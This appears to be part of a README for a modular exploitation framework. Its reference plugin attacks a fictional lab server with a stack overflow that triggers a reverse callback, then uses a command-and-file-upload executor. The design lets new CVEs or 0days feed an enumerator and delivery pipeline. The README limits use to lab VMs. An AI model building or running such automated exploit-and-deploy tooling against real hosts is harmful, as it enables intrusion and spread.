- `Fingerprint`: benign `GET /`, parses `Server: FileDump/<version>`.
- `Check`: read-only; returns vulnerable only for product `FileDump`, version `1.4.2`.
- `Exploit`: opens a local callback listener, sends
  `POST /backup` with `X-Name` = `'A' * 1024 + <8 hex IPv4><4 hex port>`
  (total 1036 bytes > 1024 trigger), waits for the reverse callback and returns
  a `ConnExecutor`.
- `Executor`: line protocol (`<cmd>\n` -> one-line response; `PUT <path> <octal-mode> <base64>\n` -> `OK`).
- `Cleanup`: no-op for the reference plugin.

**Important:** FileDump 1.4.2 is a fictional lab fixture. On a real target, a
stack overflow exploit requires binary-specific reverse engineering: exact
offset to saved return address/stack canary, NX/PIE/ASLR state, ROP/JOP chain
or shellcode for the target architecture, and a callback implementation in the
payload. The plugin interface is deliberately generic so a new CVE/0day can be
added as another `ExploitPlugin` implementation without changing the
enumerator, delivery or asset pipeline. The `ConnExecutor` is a lab protocol
adapter; real SSH/Telnet executors will implement the same `Executor` interface.

## Safety boundary

The project was requested for an isolated local-VM lab. Run it only against
self-owned Host-only lab targets. The enumerator defaults to check-only and the
FileDump reference plugin is marked `LabOnly: true`. Do not point it at public
or unauthorized hosts.
